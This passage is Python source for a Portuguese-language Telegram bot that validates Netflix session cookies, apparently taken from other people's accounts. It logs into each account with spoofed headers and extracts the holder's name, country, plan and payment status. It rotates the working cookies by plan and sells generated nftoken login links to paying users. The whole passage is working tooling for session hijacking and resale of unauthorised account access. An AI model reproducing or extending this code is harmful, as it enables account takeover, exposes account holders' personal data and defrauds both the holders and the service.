    elif max_streams == '2':
        return 'standard'
    elif max_streams == '4':
        if locale_primary == 'pt':
            return 'premium_br'
        elif locale_primary == 'en':
            return 'premium_en'
        elif locale_primary == 'es':
            return 'premium_es'
        else:
            return 'premium'
    else:
        return 'other'

def get_json_file_by_streams(stream_type):
    if stream_type == '1':
        return VALID_COOKIES_1T
    elif stream_type == '2':
        return VALID_COOKIES_2T
    elif stream_type == '4':
        return VALID_COOKIES_4T
    elif stream_type == '4_br':
        return VALID_COOKIES_4T_BR
    else:
        return None

def get_plan_display_by_type(plan_type):
    displays = {
        'basic': '🟦 Basic (1 tela)', 'standard': '🟪 Standard (2 telas)',
        'premium': '🟥 Premium (4 telas)', 'premium_br': '🇧🇷 Premium PT (4 telas)',
        'premium_en': '🇺🇸 Premium EN (4 telas)', 'premium_es': '🇪🇸 Premium ES (4 telas)',
        'other': 'Outro'
    }
    return displays.get(plan_type, 'Desconhecido')

# ============ FUNÇÃO DE EXTRAÇÃO DE INFO ============

def extract_account_info_from_text(response_text):
    result = {
        'plan': 'Desconhecido', 'max_streams': '?', 'first_name': 'N/A',
        'country': 'N/A', 'country_code': '', 'membership_status': 'UNKNOWN',
        'is_active': False, 'locale_primary': None, 'is_on_hold': False,
        'has_service': True, 'cancel_date': None, 'service_end_reason': None,
        'plan_type': 'other',
    }
    if not response_text:
        return result
    status_match = re.search(r'"membershipStatus"\s*:\s*"([^"]+)"', response_text)
    if status_match:
        result['membership_status'] = status_match.group(1)
        result['is_active'] = (result['membership_status'] == 'CURRENT_MEMBER')
    else:
        if 'CURRENT_MEMBER' in response_text:
            result['membership_status'] = 'CURRENT_MEMBER'
            result['is_active'] = True
        elif 'PAST_DUE' in response_text:
            result['membership_status'] = 'PAST_DUE'
            result['is_active'] = False
    match = re.search(r'"currentCountry"\s*:\s*"([^"]+)"', response_text)
    if match:
        result['country_code'] = match.group(1)
        result['country'] = get_country_name(result['country_code'])
    match = re.search(r'"firstName"\s*:\s*"([^"]+)"', response_text)
    if match:
        first_name = match.group(1)
        try:
            first_name = first_name.encode('latin1').decode('unicode_escape')
        except:
            pass
        result['first_name'] = first_name
    match = re.search(r'"maxStreams"\s*:\s*(\d+)', response_text)
    if match:
        max_streams = match.group(1)
        result['max_streams'] = max_streams
        locale_match = re.search(r'"userLocale"\s*:\s*\{[^}]*"locale"\s*:\s*\{[^}]*"id"\s*:\s*"([^"]+)"', response_text)
        if locale_match:
            locale_primary = get_primary_language(locale_match.group(1))
            result['locale_primary'] = locale_primary
        plan_type = get_plan_type_by_streams(max_streams, locale_primary or '', result['country_code'])
        result['plan_type'] = plan_type
        result['plan'] = get_plan_display_by_type(plan_type)
    hold_match = re.search(r'"growthHoldMetadata"\s*:\s*\{[^}]*"isUserOnHold"\s*:\s*(true|false)', response_text, re.DOTALL)
    if hold_match:
        result['is_on_hold'] = hold_match.group(1) == 'true'
        reason_match = re.search(r'"serviceEndReason"\s*:\s*"([^"]+)"', response_text)
        if reason_match:
            result['service_end_reason'] = reason_match.group(1)
    if not result['is_on_hold']:
        on_hold_match = re.search(r'"isUserOnHold"\s*:\s*(true|false)', response_text)
        if on_hold_match:
            result['is_on_hold'] = on_hold_match.group(1) == 'true'
    has_service_match = re.search(r'"hasService"\s*:\s*(true|false)', response_text)
    if has_service_match:
        result['has_service'] = has_service_match.group(1) == 'true'
    cancel_match = re.search(r'"cancelDate"\s*:\s*"([^"]+)"', response_text)
    if cancel_match:
        result['cancel_date'] = cancel_match.group(1)
    payment_error_patterns = [
        (r"We can['’]?t process your payment", "SERVICE_END_PAYMENT_FAILURE"),
        (r"We cannot process your payment", "SERVICE_END_PAYMENT_FAILURE"),
        (r"Your payment didn['’]?t go through", "SERVICE_END_PAYMENT_FAILURE"),
    ]
    if not result.get('is_on_hold'):
        for pattern, reason in payment_error_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                result['is_on_hold'] = True
                result['service_end_reason'] = reason
                break
    if result['is_on_hold'] or not result['has_service']:
        result['is_active'] = False
    if result.get('cancel_date'):
        try:
            cancel_date = datetime.fromisoformat(result['cancel_date'].replace('Z', '+00:00'))
            if cancel_date.date() <= date.today():
                result['is_active'] = False
        except:
            pass
    return result

# ============ VERIFICAÇÃO DE COOKIE ============

def check_cookie_validity_simple(cookie_content):
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return False, "Cookie invalido", None
        netflix_id = cookie_dict.get(REQUIRED_COOKIE)
        if not netflix_id:
            return False, "NetflixId nao encontrado", None
        session = requests.Session()
        headers = get_realistic_headers()
        session.headers.update(headers)
        for name, value in cookie_dict.items():
            session.cookies.set(name, value)
        response = session.get('https://www.netflix.com/account', timeout=REQUEST_TIMEOUT, allow_redirects=True)
        if response.status_code != 200:
            return False, f"HTTP {response.status_code}", None
        account_info = extract_account_info_from_text(response.text)
        if 'payment' in response.url or 'updatepayment' in response.url:
            return False, f"Redirecionado para pagamento: {response.url}", account_info
        if account_info.get('is_on_hold'):
            reason = account_info.get('service_end_reason', 'sem método de pagamento')
            return False, f"Conta em HOLD: {reason}", account_info
        if not account_info.get('has_service', True):
            return False, "Serviço inativo (hasService=false)", account_info
        cancel_date_str = account_info.get('cancel_date')
        if cancel_date_str:
            try:
                cancel_date = datetime.fromisoformat(cancel_date_str.replace('Z', '+00:00'))
                if cancel_date.date() <= date.today():
                    return False, f"Conta cancelada em {cancel_date.date()}", account_info
            except:
                pass
        if not account_info.get('is_active', False):
            return False, f"Conta {account_info.get('membership_status', 'INATIVA')}", account_info
        result, gen_error = generate_nftoken_link(cookie_content)
        if not result:
            return False, f"Falha ao gerar link: {gen_error}", account_info
        return True, "OK", account_info
    except requests.exceptions.Timeout:
        return False, "Timeout", None
    except Exception as e:
        return False, str(e), None

def get_cookie_account_info(cookie_content):
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return None
        session = requests.Session()
        headers = get_realistic_headers()
        session.headers.update(headers)
        for name, value in cookie_dict.items():
            session.cookies.set(name, value)
        response = session.get('https://www.netflix.com/account', timeout=REQUEST_TIMEOUT, allow_redirects=True)
        return extract_account_info_from_text(response.text)
    except Exception as e:
        return None

# ============ COOKIE ROTATOR - ROUND ROBIN PURO ============

class CookieRotator:
    def __init__(self):
        self.lock = Lock()
        self.current_indexes = load_rotator_indexes()
        for stream in ['1', '2', '4', '4_br']:
            if stream not in self.current_indexes:
                self.current_indexes[stream] = 0
        self.cookies_cache = {'1': [], '2': [], '4': [], '4_br': []}
        self.stats = {
            '1': {'valid': 0, 'used': 0}, '2': {'valid': 0, 'used': 0},
            '4': {'valid': 0, 'used': 0}, '4_br': {'valid': 0, 'used': 0},
        }
        self.load_all_cookies()

    def load_cookies_from_file(self, json_file, stream_type):
        try:
            if json_file.exists():
                with open(json_file, 'r', encoding='utf-8', errors='ignore') as f:
                    data = json.load(f)
                    cookies = data.get('cookies', [])
                    self.cookies_cache[stream_type] = cookies
                    self.stats[stream_type]['valid'] = len(cookies)
                    safe_print(f"📊 Carregados {len(cookies)} cookies ({stream_type} tela)")
            else:
                self.cookies_cache[stream_type] = []
                self.stats[stream_type]['valid'] = 0
        except Exception as e:
            safe_print(f"Erro ao carregar cookies de {stream_type} tela: {e}")
            self.cookies_cache[stream_type] = []

    def load_all_cookies(self):
        self.load_cookies_from_file(VALID_COOKIES_1T, '1')
        self.load_cookies_from_file(VALID_COOKIES_2T, '2')
        self.load_cookies_from_file(VALID_COOKIES_4T, '4')
        self.load_cookies_from_file(VALID_COOKIES_4T_BR, '4_br')
        self.migrate_br_cookies()
        total = sum(self.stats[t]['valid'] for t in ['1', '2', '4', '4_br'])
        safe_print(f"📊 Total: {total} contas validas "
                   f"(1t: {self.stats['1']['valid']}, "
                   f"2t: {self.stats['2']['valid']}, "
                   f"4t: {self.stats['4']['valid']}, "
                   f"4t-PT: {self.stats['4_br']['valid']})")

    def _is_premium_br(self, c):
        locale = c.get('locale_primary') or ''
        max_streams = str(c.get('max_streams') or '')
        streams_ok = (max_streams in ('4', '?', '')) or (c.get('plan_type') == 'premium_br')
        return streams_ok and (locale == 'pt')

    def migrate_br_cookies(self):
        br_to_add = []
        remaining_in_4 = []
        for c in self.cookies_cache.get('4', []):
            if self._is_premium_br(c):
                existing_ids = {x.get('netflix_id') for x in self.cookies_cache.get('4_br', [])}
                if c.get('netflix_id') not in existing_ids:
                    br_to_add.append(c)
            else:
                remaining_in_4.append(c)
        revert_to_4 = []
        keep_in_4_br = []
        for c in self.cookies_cache.get('4_br', []):
            if self._is_premium_br(c):
                keep_in_4_br.append(c)
            else:
                revert_to_4.append(c)
        changed = False
        if br_to_add:
            safe_print(f"🔀 Movendo {len(br_to_add)} contas para '4_br' (locale pt)...")
            keep_in_4_br.extend(br_to_add)
            changed = True
        if revert_to_4:
            safe_print(f"🔀 Revertendo {len(revert_to_4)} contas de '4_br' para '4' (não são pt)...")
            existing_ids = {x.get('netflix_id') for x in remaining_in_4}
            for c in revert_to_4:
                if c.get('netflix_id') not in existing_ids:
                    remaining_in_4.append(c)
            changed = True
        if changed:
            self.cookies_cache['4'] = remaining_in_4
            self.cookies_cache['4_br'] = keep_in_4_br
            self.stats['4']['valid'] = len(remaining_in_4)
            self.stats['4_br']['valid'] = len(keep_in_4_br)
            self.save_cookies_to_file(VALID_COOKIES_4T, '4')
            self.save_cookies_to_file(VALID_COOKIES_4T_BR, '4_br')
            safe_print(f"   ✅ Saneamento concluído: {self.stats['4']['valid']} Premium (não-PT), "
                       f"{self.stats['4_br']['valid']} Premium PT")

    def save_cookies_to_file(self, json_file, stream_type):
        try:
            cookies = self.cookies_cache[stream_type]
            data_to_save = []
            for c in cookies:
                c_copy = c.copy()
                if 'content' in c_copy:
                    del c_copy['content']
                if 'last_link' in c_copy:
                    del c_copy['last_link']
                data_to_save.append(c_copy)
            with open(json_file, 'w', encoding='utf-8', errors='ignore') as f:
                json.dump({'cookies': data_to_save, 'last_update': datetime.now().isoformat()}, f, indent=2, ensure_ascii=False)
        except Exception as e:
            safe_print(f"Erro ao salvar cookies de {stream_type} tela: {e}")

    def save_all_cookies(self):
        self.save_cookies_to_file(VALID_COOKIES_1T, '1')
        self.save_cookies_to_file(VALID_COOKIES_2T, '2')
        self.save_cookies_to_file(VALID_COOKIES_4T, '4')
        self.save_cookies_to_file(VALID_COOKIES_4T_BR, '4_br')

    def save_indexes(self):
        save_rotator_indexes(self.current_indexes)

    def add_valid_cookie(self, cookie_file, cookie_content, link_info, account_info=None):
        with self.lock:
            netflix_id = extract_netflix_id_from_content(cookie_content)
            if netflix_id:
                for stream_type in ['1', '2', '4', '4_br']:
                    for existing in self.cookies_cache[stream_type]:
                        if existing.get('netflix_id') == netflix_id:
                            safe_print(f"⚠️ Conta duplicada ignorada")
                            return
            plan = account_info.get('plan', 'Desconhecido') if account_info else "Desconhecido"
            plan_type = account_info.get('plan_type', 'other') if account_info else 'other'
            max_streams = account_info.get('max_streams', '?') if account_info else '?'
            locale_primary = account_info.get('locale_primary', '') if account_info else ''
            country_code = account_info.get('country_code', '') if account_info else ''
            if max_streams == '4':
                if locale_primary == 'pt':
                    stream_type = '4_br'
                else:
                    stream_type = '4'
            elif max_streams in ['1', '2']:
                stream_type = str(max_streams)
            else:
                if plan_type in ['basic', 'mobile']:
                    stream_type = '1'
                elif plan_type == 'standard':
                    stream_type = '2'
                elif plan_type == 'premium_br':
                    stream_type = '4_br'
                elif plan_type in ['premium', 'premium_en', 'premium_es']:
                    stream_type = '4'
                else:
                    safe_print(f"⚠️ Plano não classificado: {plan} - {max_streams} telas - país {country_code}")
                    return
            cookie_data = {
                'file': str(cookie_file), 'name': cookie_file.name, 'netflix_id': netflix_id,
                'first_seen': datetime.now().isoformat(), 'times_used': 0, 'last_used': None,
                'plan': plan, 'plan_type': plan_type, 'max_streams': max_streams,
                'first_name': account_info.get('first_name', 'N/A') if account_info else 'N/A',
                'country': account_info.get('country', 'N/A') if account_info else 'N/A',
                'country_code': country_code, 'locale_primary': locale_primary,
            }
            existing = next((c for c in self.cookies_cache[stream_type] if c['name'] == cookie_file.name), None)
            if existing:
                existing.update(cookie_data)
                existing['times_used'] += 1
            else:
                self.cookies_cache[stream_type].append(cookie_data)
                self.stats[stream_type]['valid'] += 1
            self.save_cookies_to_file(get_json_file_by_streams(stream_type), stream_type)

    def get_random_cookie_by_streams(self, stream_type):
        with self.lock:
            stream = str(stream_type)
            if stream not in ['1', '2', '4', '4_br']:
                return None
            cookies = self.cookies_cache.get(stream, [])
            if not cookies:
                return None
            valid_cookies = [c for c in cookies if Path(c['file']).exists()]
            if len(valid_cookies) != len(cookies):
                self.cookies_cache[stream] = valid_cookies
                self.stats[stream]['valid'] = len(valid_cookies)
                self.save_cookies_to_file(get_json_file_by_streams(stream), stream)
                cookies = valid_cookies
            if not cookies:
                return None
            idx = self.current_indexes.get(stream, 0)
            if idx >= len(cookies):
                idx = 0
                self.current_indexes[stream] = 0
                self.save_indexes()
            chosen = cookies[idx]
            self.current_indexes[stream] = (idx + 1) % len(cookies)
            self.save_indexes()
            chosen['times_used'] = chosen.get('times_used', 0) + 1
            self.stats[stream]['used'] += 1
            self.save_cookies_to_file(get_json_file_by_streams(stream), stream)
            return chosen

    def get_random_cookie_by_plan_type(self, plan_type):
        if plan_type in ['basic', 'mobile']:
            return self.get_random_cookie_by_streams('1')
        elif plan_type == 'standard':
            return self.get_random_cookie_by_streams('2')
        elif plan_type == 'premium_br':
            return self.get_random_cookie_by_streams('4_br')
        elif plan_type in ['premium', 'premium_en', 'premium_es']:
            return self.get_random_cookie_by_streams('4')
        else:
            return None

    def get_random_cookie_by_plan_and_primary_language(self, plan_type, primary_lang):
        with self.lock:
            if plan_type in ['basic', 'mobile']:
                stream = '1'
            elif plan_type == 'standard':
                stream = '2'
            elif plan_type == 'premium_br':
                stream = '4_br'
            elif plan_type in ['premium', 'premium_en', 'premium_es']:
                stream = '4'
            else:
                return None
            cookies = self.cookies_cache.get(stream, [])
            if not cookies:
                return None
            filtered = []
            for c in cookies:
                c_plan_type = c.get('plan_type', 'other')
                c_lang = c.get('locale_primary', '')
                plan_match = False
                if plan_type == 'premium_br':
                    plan_match = (c_lang == 'pt' and c_plan_type in ['premium', 'premium_br'])
                elif plan_type == 'premium_en':
                    plan_match = (c_plan_type == 'premium_en' or 
                                 (c_plan_type in ['premium', 'premium_en'] and c_lang == 'en'))
                elif plan_type == 'premium_es':
                    plan_match = (c_plan_type == 'premium_es' or 
                                 (c_plan_type in ['premium', 'premium_es'] and c_lang == 'es'))
                else:
                    plan_match = (c_plan_type == plan_type)
                if plan_match and c_lang == primary_lang:
                    filtered.append(c)
            if not filtered:
                return None
            idx = self.current_indexes.get(stream, 0)
            if idx >= len(filtered):
                idx = 0
                self.current_indexes[stream] = 0
                self.save_indexes()
            chosen = filtered[idx]
            self.current_indexes[stream] = (idx + 1) % len(filtered)
            self.save_indexes()
            chosen['times_used'] = chosen.get('times_used', 0) + 1
            self.save_cookies_to_file(get_json_file_by_streams(stream), stream)
            return chosen

    def get_cookie_by_name(self, name):
        for stream in ['1', '2', '4', '4_br']:
            for c in self.cookies_cache.get(stream, []):
                if c['name'] == name:
                    return c
        return None

    def get_next_cookie_preview(self, stream_type):
        stream = str(stream_type)
        cookies = self.cookies_cache.get(stream, [])
        if not cookies:
            return None
        idx = self.current_indexes.get(stream, 0)
        if idx >= len(cookies):
            idx = 0
        return cookies[idx]['name']

    def remove_cookie(self, cookie_name):
        with self.lock:
            for stream in ['1', '2', '4', '4_br']:
                removed = False
                self.cookies_cache[stream] = [c for c in self.cookies_cache[stream] if c['name'] != cookie_name]
                if len(self.cookies_cache[stream]) != self.stats[stream]['valid']:
                    self.stats[stream]['valid'] = len(self.cookies_cache[stream])
                    removed = True
                if removed:
                    self.save_cookies_to_file(get_json_file_by_streams(stream), stream)

    def get_stats(self):
        total = sum(self.stats[t]['valid'] for t in ['1', '2', '4', '4_br'])
        return {
            'total_valid': total,
            'by_stream': {
                '1': self.stats['1']['valid'], '2': self.stats['2']['valid'],
                '4': self.stats['4']['valid'], '4_br': self.stats['4_br']['valid'],
            },
            'used': {
                '1': self.stats['1']['used'], '2': self.stats['2']['used'],
                '4': self.stats['4']['used'], '4_br': self.stats['4_br']['used'],
            },
            'current_index': {
                '1': self.current_indexes.get('1', 0), '2': self.current_indexes.get('2', 0),
                '4': self.current_indexes.get('4', 0), '4_br': self.current_indexes.get('4_br', 0),
            }
        }

    def reset_round_robin(self):
        with self.lock:
            for stream in ['1', '2', '4', '4_br']:
                self.current_indexes[stream] = 0
            self.save_indexes()
            safe_print("🔄 Índices Round-Robin resetados (volta ao início)")

# ============ CRIAÇÃO DA INSTÂNCIA ============

try:
    cookie_rotator = CookieRotator()
    safe_print("✅ CookieRotator inicializado com sucesso!")
    show_rotator_status()
except Exception as e:
    safe_print(f"❌ Erro ao inicializar CookieRotator: {e}")
    cookie_rotator = None

# ============ FUNÇÕES AUXILIARES ============

def get_cookie_files():
    if not COOKIE_DIR.exists():
        COOKIE_DIR.mkdir(parents=True, exist_ok=True)
        return []
    return [f for f in COOKIE_DIR.iterdir() if f.is_file() and f.name.endswith('.txt')]

def read_cookie_file(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            if not content.strip():
                return None, "Arquivo vazio"
            clean = extract_netflix_cookie(content)
            if clean:
                return clean, None
            return None, "Nenhum NetflixId encontrado"
    except Exception as e:
        return None, str(e)

def remove_invalid_cookie(cookie_file, reason):
    try:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe_reason = re.sub(r'[^a-zA-Z0-9]', '_', reason)[:30]
        new_name = f"{timestamp}_{safe_reason}_{cookie_file.name}"
        destino = REMOVED_DIR / new_name
        shutil.move(str(cookie_file), str(destino))
        if cookie_rotator:
            cookie_rotator.remove_cookie(cookie_file.name)
        return True
    except Exception:
        try:
            cookie_file.unlink()
        except:
            pass
        return False

def save_cookie_from_file(file_content, filename):
    try:
        if isinstance(file_content, (bytes, bytearray)):
            content = file_content.decode('utf-8', errors='ignore')
        else:
            content = str(file_content)
        cookies_clean = extract_all_cookies_from_text(content)
        if not cookies_clean:
            return False, "Nenhum NetflixId encontrado"
        saved_count = 0
        base_name = os.path.splitext(filename)[0]
        for i, clean_content in enumerate(cookies_clean):
            fname = filename if len(cookies_clean) == 1 else f"{base_name}_{i+1}.txt"
            file_path = COOKIE_DIR / fname
            with open(file_path, 'w', encoding='utf-8') as f:
                f.write(clean_content)
            is_valid, error, account_info = check_cookie_validity_simple(clean_content)
            if is_valid:
                if not account_info:
                    account_info = get_cookie_account_info(clean_content)
                if account_info and cookie_rotator:
                    result, _ = generate_nftoken_link(clean_content)
                    if result:
                        cookie_rotator.add_valid_cookie(file_path, clean_content, result, account_info)
                        saved_count += 1
                    else:
                        remove_invalid_cookie(file_path, "Falha ao gerar link")
                else:
                    remove_invalid_cookie(file_path, "Sem informações")
            else:
                remove_invalid_cookie(file_path, error)
        return saved_count > 0, f"✅ Salvos {saved_count} de {len(cookies_clean)} cookies"
    except Exception as e:
        return False, str(e)

def convert_to_tv_link(original_link):
    match = re.search(r'nftoken=([^&\s]+)', original_link)
    if match:
        return f"https://netflix.com/tv2?nftoken={match.group(1)}"
    return original_link

def get_devices_count(cookie_content):
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return 0
        session = requests.Session()
        headers = get_realistic_headers()
        session.headers.update(headers)
        for name, value in cookie_dict.items():
            session.cookies.set(name, value)
        response = session.get('https://www.netflix.com/account/access/devices', timeout=REQUEST_TIMEOUT, allow_redirects=True)
        if response.status_code != 200:
            return 0
        match = re.search(r'netflix\.reactContext\s*=\s*({.*?});', response.text, re.DOTALL)
        if match:
            data = json.loads(match.group(1))
            devices = data.get('models', {}).get('deviceManagementModel', {}).get('data', [])
            return len(devices) if isinstance(devices, list) else 0
    except:
        pass
    return 0

# ============ FUNÇÃO DE SCAN ============

def scan_and_update_valid_cookies():
    safe_print("🔍 Scan iniciado: verificando contas na pasta...")
    cookie_files = get_cookie_files()
    safe_print(f"📁 Encontrados {len(cookie_files)} arquivos")
    seen_netflix_ids = set()
    stats = {'valid': 0, 'invalid': 0, 'hold': 0, 'canceled': 0, 'payment_error': 0}
    for cookie_file in cookie_files:
        if not cookie_rotator:
            safe_print("❌ CookieRotator não inicializado")
            break
        existing = cookie_rotator.get_cookie_by_name(cookie_file.name)
        if existing:
            continue
        cookie_content, error = read_cookie_file(cookie_file)
        if error:
            safe_print(f"❌ Erro ao ler {cookie_file.name}: {error}")
            remove_invalid_cookie(cookie_file, error)
            stats['invalid'] += 1
            continue
        netflix_id = extract_netflix_id_from_content(cookie_content)
        if netflix_id in seen_netflix_ids:
            safe_print(f"⚠️ Conta duplicada removida: {cookie_file.name}")
            remove_invalid_cookie(cookie_file, "Conteúdo duplicado")
            stats['invalid'] += 1
            continue
        is_valid, err, acc_info = check_cookie_validity_simple(cookie_content)
        if not is_valid:
            if "HOLD" in err or "hold" in err or "suspensa" in err:
                stats['hold'] += 1
                safe_print(f"⛔ Conta em HOLD: {cookie_file.name} - {err}")
            elif "cancelada" in err or "cancelado" in err:
                stats['canceled'] += 1
                safe_print(f"⛔ Conta CANCELADA: {cookie_file.name} - {err}")
            elif "pagamento" in err or "payment" in err:
                stats['payment_error'] += 1
                safe_print(f"💳 Erro de pagamento: {cookie_file.name} - {err}")
            else:
                stats['invalid'] += 1
                safe_print(f"❌ Conta invalida {cookie_file.name}: {err}")
            remove_invalid_cookie(cookie_file, err)
            continue
        if not acc_info:
            acc_info = get_cookie_account_info(cookie_content)
        if acc_info and cookie_rotator:
            result, _ = generate_nftoken_link(cookie_content)
            if result:
                cookie_rotator.add_valid_cookie(cookie_file, cookie_content, result, acc_info)
                seen_netflix_ids.add(netflix_id)
                stats['valid'] += 1
                plan_display = acc_info.get('plan', 'Desconhecido')
                max_streams = acc_info.get('max_streams', '?')
                country = acc_info.get('country_code', '?')
                safe_print(f"✅ Conta valida: {cookie_file.name} - {plan_display} ({max_streams} telas) [{country}]")
            else:
                stats['invalid'] += 1
                remove_invalid_cookie(cookie_file, "Falha ao gerar link")
        else:
            stats['invalid'] += 1
            remove_invalid_cookie(cookie_file, "Sem informações")
    if cookie_rotator:
        rotator_stats = cookie_rotator.get_stats()
        safe_print(f"📊 Scan finalizado: {rotator_stats['total_valid']} contas validas")
        safe_print(f"   ✅ Válidas: {stats['valid']} | ❌ Inválidas: {stats['invalid']}")
        safe_print(f"   ⛔ Hold: {stats['hold']} | ⛔ Canceladas: {stats['canceled']} | 💳 Erro Pagamento: {stats['payment_error']}")

# ============ CRÉDITOS E PAGAMENTO ============

def add_daily_credits(user_id):
    from config import ADMIN_ID
    import asyncio
    user_data = UserManagerAdapter.get(user_id)
    if not user_data:
        return False
    user_balance = user_data.get('balance', 0)
    last_credit_date = user_data.get('last_credit_date', '')
    today = datetime.now().date().isoformat()
    if last_credit_date == today:
        return False
    if last_credit_date:
        try:
            last_date = datetime.fromisoformat(last_credit_date).date()
            if (datetime.now().date() - last_date).days < CREDITS_INTERVAL_DAYS:
                return False
        except:
            pass
    if user_balance >= FREE_CREDITS_PER_DAY:
        return False
    UserManagerAdapter.add_balance(user_id, FREE_CREDITS_PER_DAY)
    UserManagerAdapter.users()[str(user_id)]['last_credit_date'] = today
    UserManagerAdapter.save()
    username = user_data.get('username') or user_data.get('first_name', str(user_id))
    try:
        loop = asyncio.get_event_loop()
        if loop.is_running():
            asyncio.create_task(send_credit_notification(ADMIN_ID, user_id, username))
        else:
            loop.run_until_complete(send_credit_notification(ADMIN_ID, user_id, username))
    except:
        pass
    return True

async def send_credit_notification(admin_id, user_id, username):
    from telegram import Bot
    from config import BOT_TOKEN
    try:
        text = (
            f"🎁 **CRÉDITO GRÁTIS CONCEDIDO**\n\n"
            f"👤 Usuário: @{username}\n"
            f"🆔 ID: `{user_id}`\n"
            f"💰 Valor: R$ {FREE_CREDITS_PER_DAY:.2f}\n"
            f"📅 Data: {datetime.now().strftime('%d/%m/%Y %H:%M')}\n\n"
            f"💡 Próximo crédito disponível em 7 dias."
        )
        bot = Bot(token=BOT_TOKEN)
        await bot.send_message(chat_id=admin_id, text=text, parse_mode="Markdown")
    except Exception as e:
        print(f"Erro ao enviar notificação de crédito grátis: {e}")

def can_generate_paid_link(user_id, amount):
    user_data = UserManagerAdapter.get(user_id)
    if not user_data:
        return False, 0
    add_daily_credits(user_id)
    user_data = UserManagerAdapter.get(user_id)
    balance = user_data.get('balance', 0)
    if balance >= amount:
        return True, balance
    else:
        return False, balance

def use_paid_link(user_id, amount):
    if UserManagerAdapter.remove_balance(user_id, amount):
        UserManagerAdapter.save()
        return True
    return False

def record_link_generated(user_id, link_info, tv_link, cookie_used, amount, plan, max_streams, first_name, country, locale_primary, devices):
    pass

def get_referrer_safe(user_id):
    return AffiliateManagerAdapter.get_referrer(user_id)

async def run_sync(func, *args, **kwargs):
    import asyncio
    import concurrent.futures
    loop = asyncio.get_event_loop()
    with concurrent.futures.ThreadPoolExecutor() as pool:
        return await loop.run_in_executor(pool, lambda: func(*args, **kwargs))

async def send_message_safe(context, chat_id, text, reply_markup=None, parse_mode=None):
    try:
        if reply_markup:
            return await context.bot.send_message(chat_id=chat_id, text=text, reply_markup=reply_markup, parse_mode=parse_mode)
        else:
            return await context.bot.send_message(chat_id=chat_id, text=text, parse_mode=parse_mode)
    except Exception as e:
        print(f"Erro ao enviar msg: {e}")
        return None

async def handle_insufficient_balance(update, context, plan_name, price):
    text = "❌ Saldo insuficiente!\n\nEscolha uma forma de pagamento:"
    keyboard = [
        [InlineKeyboardButton("🇧🇷 PIX", callback_data="add_balance")],
        [InlineKeyboardButton("🔙 Voltar", callback_data="start")]
    ]
    msg = update.callback_query.message if update.callback_query else update.message
    await send_message_safe(context, msg.chat_id, text, InlineKeyboardMarkup(keyboard))

# ============ VERIFICAÇÃO DE PLANO (CORRIGIDA) ============

def verify_account_plan_real(cookie_content, expected_plan):
    """
    ✅ PATCH A aplicado:
      - Checa redirecionamento para /updatepayment
      - Checa membership_status / is_active (PAST_DUE, etc.)
      - Mantém checagens originais (HOLD, hasService, cancelDate, plano)
    """
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return False, "Cookie invalido", None
        session = requests.Session()
        headers = get_realistic_headers()
        session.headers.update(headers)
        for name, value in cookie_dict.items():
            session.cookies.set(name, value)
        response = session.get('https://www.netflix.com/account', timeout=REQUEST_TIMEOUT, allow_redirects=True)
        if response.status_code != 200:
            return False, f"HTTP {response.status_code}", None

        # ✅ NOVO: redirect para página de pagamento
        if 'payment' in response.url or 'updatepayment' in response.url:
            return False, f"Redirecionado para pagamento: {response.url}", None

        account_info = extract_account_info_from_text(response.text)

        # ✅ NOVO: checa inatividade / PAST_DUE / não-CURRENT_MEMBER
        if not account_info.get('is_active', False):
            status = account_info.get('membership_status', 'INATIVA')
            return False, f"Conta {status}", account_info

        if account_info.get('is_on_hold'):
            reason = account_info.get('service_end_reason', 'sem método de pagamento')
            return False, f"Conta em HOLD: {reason}", account_info

        if not account_info.get('has_service', True):
            return False, "Serviço inativo (hasService=false)", account_info

        cancel_date_str = account_info.get('cancel_date')
        if cancel_date_str:
            try:
                cancel_date = datetime.fromisoformat(cancel_date_str.replace('Z', '+00:00'))
                if cancel_date.date() <= date.today():
                    return False, f"Conta cancelada em {cancel_date.date()}", account_info
            except:
                pass

        max_streams = account_info.get('max_streams', '?')
        plan_type = account_info.get('plan_type', 'other')
        if plan_type == 'other' and max_streams != '?':
            locale = account_info.get('locale_primary', '')
            country = account_info.get('country_code', '')
            plan_type = get_plan_type_by_streams(max_streams, locale, country)
        expected_lower = expected_plan.lower()
        is_match = False
        if expected_lower == 'basic':
            is_match = plan_type == 'basic'
        elif expected_lower == 'standard':
            is_match = plan_type == 'standard'
        elif expected_lower in ['premium', 'premium_br', 'premium_en', 'premium_es']:
            is_match = plan_type in ['premium', 'premium_br', 'premium_en', 'premium_es']
            if is_match:
                locale = account_info.get('locale_primary') or ''
                if expected_lower == 'premium_br':
                    is_match = (locale == 'pt')
                elif expected_lower == 'premium_en':
                    is_match = (locale == 'en')
                elif expected_lower == 'premium_es':
                    is_match = (locale == 'es')
                elif expected_lower == 'premium':
                    is_match = (locale != 'pt')
        return is_match, f"Plano: {account_info.get('plan')} ({max_streams} telas)", account_info
    except Exception as e:
        return False, f"Erro: {str(e)}", None

# ============ GERADOR DE LINK UNIFICADO (PATCH B APLICADO) ============

async def generate_link_handler(update: Update, context: ContextTypes.DEFAULT_TYPE, plan_key: str):
    plan_config = PLAN_CONFIG.get(plan_key)
    if not plan_config:
        await send_message_safe(context, update.effective_chat.id, "❌ Plano inválido!")
        return
    
    user_id = update.effective_user.id
    username = update.effective_user.username
    first_name = update.effective_user.first_name
    prices = get_netflix_prices()
    
    amount = prices.get(plan_config['price_key'], plan_config['default_price'])
    plan_display_name = plan_config['name']
    
    if update.callback_query:
        await update.callback_query.answer()
        msg = update.callback_query.message
    else:
        msg = update.message
    
    processing_msg = await send_message_safe(context, msg.chat_id, f"🔄 Gerando link {plan_display_name}...")
    
    def sync_gen():
        try:
            add_daily_credits(user_id)
            can_pay, _ = can_generate_paid_link(user_id, amount)
            if not can_pay:
                return {"error": "insufficient"}
            
            if not cookie_rotator:
                return {"error": "❌ CookieRotator não inicializado"}
            
            max_attempts = MAX_ATTEMPTS_PER_LINK
            already_tried = set()
            
            for attempt in range(max_attempts):
                selected = None
                
                if plan_config.get('lang_override'):
                    lang_plan_type = plan_config.get('lang_override')
                    selected = cookie_rotator.get_random_cookie_by_plan_and_primary_language(
